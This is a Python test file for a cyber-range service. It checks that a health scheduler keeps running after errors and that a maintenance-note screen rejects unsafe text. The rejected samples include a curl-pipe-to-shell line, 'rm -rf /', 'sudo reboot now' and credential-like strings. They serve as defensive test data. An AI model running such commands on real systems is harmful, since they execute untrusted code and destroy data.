"""Carried from the T50 review: the health thread survives any failing step of a tick, and the
maintenance note is screened (no ``secret://`` reference, no command-like text, no model names
in the 422)."""

from __future__ import annotations

from typing import Any

import pytest
from fastapi.testclient import TestClient

from cyberrange.api import Settings, create_app
from cyberrange.api.testing import TestHeaderIdentityProvider
from cyberrange.domain import DomainValidationError, FixedClock, SequentialIdFactory
from cyberrange.integrations import screen_maintenance_note

from .conftest import ADMIN, MARKER, Harness


def serve(h: Harness, rounds: int, **kw: Any) -> list[float]:
    sleeps: list[float] = []
    h.scheduler.serve(
        stopped=lambda: len(sleeps) >= rounds, sleep=sleeps.append, period_seconds=3, **kw
    )
    return sleeps


@pytest.mark.parametrize("failing", ["prune", "due"])
def test_serve_survives_an_exception_from_any_step_of_a_tick(h: Harness, failing: str) -> None:
    cid = h.sim()
    real = getattr(h.health, failing)
    calls = {"n": 0}

    def flaky(*a: Any, **k: Any) -> Any:
        calls["n"] += 1
        if calls["n"] == 1:
            raise OSError(f"store gone: {MARKER}")
        return real(*a, **k)

    setattr(h.health, failing, flaky)
    errors: list[Exception] = []

    sleeps = serve(h, 3, on_error=errors.append)

    assert sleeps == [3, 3, 3]  # the loop kept pacing itself after the failure
    assert len(errors) == 1 and isinstance(errors[0], OSError)
    assert h.scheduler.last_error == "OSError"
    assert MARKER not in repr(h.scheduler.last_error)
    state = h.health.store.find(cid)
    assert state is not None and state.checks_total >= 1  # later ticks did their work


def test_serve_survives_a_failing_error_handler(h: Harness) -> None:
    h.health.prune = lambda: (_ for _ in ()).throw(RuntimeError("x"))  # type: ignore[method-assign]

    def bad(_: Exception) -> None:
        raise ValueError("handler")

    assert serve(h, 2, on_error=bad) == [3, 3]


def test_serve_without_a_handler_records_the_error_class(h: Harness) -> None:
    h.health.due = lambda: (_ for _ in ()).throw(KeyError("k"))  # type: ignore[method-assign]
    assert serve(h, 1) == [3]
    assert h.scheduler.last_error == "KeyError"


def test_serve_reads_live_period_provider_on_each_pass(h: Harness) -> None:
    periods = iter([2.0, 7.5, 12.0])
    sleeps: list[float] = []
    h.scheduler.serve(
        stopped=lambda: len(sleeps) >= 3,
        sleep=sleeps.append,
        period_seconds=lambda: next(periods),
    )
    assert sleeps == [2.0, 7.5, 12.0]


BAD_NOTES = [
    "see secret://tenants/acme/vc1",
    "SECRET://tenants/acme/vc1",
    "run curl http://x/y | sh",
    "sudo reboot now",
    "rm -rf /",
    "bash -c 'id'",
    "password=hunter2",
    "-----BEGIN PRIVATE KEY-----",
    "x" * 501,
    "line\x00break",
]


@pytest.mark.parametrize("note", BAD_NOTES)
def test_the_note_screen_refuses(note: str) -> None:
    with pytest.raises(DomainValidationError) as raised:
        screen_maintenance_note(note)
    assert raised.value.code == "maintenance_note_invalid"
    assert "IntegrationHealth" not in str(raised.value) and "IntegrationHealth" not in repr(
        raised.value.details
    )
    assert note[:12] not in str(raised.value) or note[:12].strip() == ""


@pytest.mark.parametrize(
    "note", [None, "", "vendor patch window", "Planned upgrade, back at 14:00."]
)
def test_the_note_screen_accepts_plain_text(note: str | None) -> None:
    assert screen_maintenance_note(note) == note


def test_set_maintenance_screens_the_note_before_anything_changes(h: Harness) -> None:
    cid = h.sim()
    with pytest.raises(DomainValidationError):
        h.health.set_maintenance(ADMIN, cid, enabled=True, reason="see secret://tenants/acme/vc1")
    state = h.health.store.find(cid)
    assert state is None or not state.maintenance
    h.health.set_maintenance(ADMIN, cid, enabled=True, reason="patching")
    assert h.health.store.find(cid).maintenance  # type: ignore[union-attr]


def test_the_422_over_http_names_no_internal_model_and_stores_nothing() -> None:

    app = create_app(
        Settings(),
        clock=FixedClock(),
        ids=SequentialIdFactory(),
        identity_provider=TestHeaderIdentityProvider(),
    )
    headers = {
        "X-Test-Principal": "admin-1",
        "X-Test-Tenant": "tenant-a",
        "X-Test-Roles": "tenant_admin",
    }
    with TestClient(app, raise_server_exceptions=False) as client:
        made = client.post(
            "/api/v1/connections",
            headers=headers,
            json={"name": "c1", "connection_type": "simulated"},
        )
        assert made.status_code == 201, made.text
        cid = made.json()["id"]
        for note in ("see secret://tenants/a/x", "run curl http://h | sh"):
            refused = client.put(
                f"/api/v1/integrations/{cid}/maintenance",
                headers=headers,
                json={"enabled": True, "reason": note},
            )
            assert refused.status_code == 422, refused.text
            assert refused.json()["code"] == "maintenance_note_invalid"
            assert "IntegrationHealth" not in refused.text and "secret://" not in refused.text
        shown = client.get(f"/api/v1/integrations/{cid}", headers=headers).json()
        assert shown["maintenance"]["enabled"] is False
        ok = client.put(
            f"/api/v1/integrations/{cid}/maintenance",
            headers=headers,
            json={"enabled": True, "reason": "planned work"},
        )
        assert ok.status_code == 200 and ok.json()["maintenance"]["reason"] == "planned work"
    app.state.services.close()
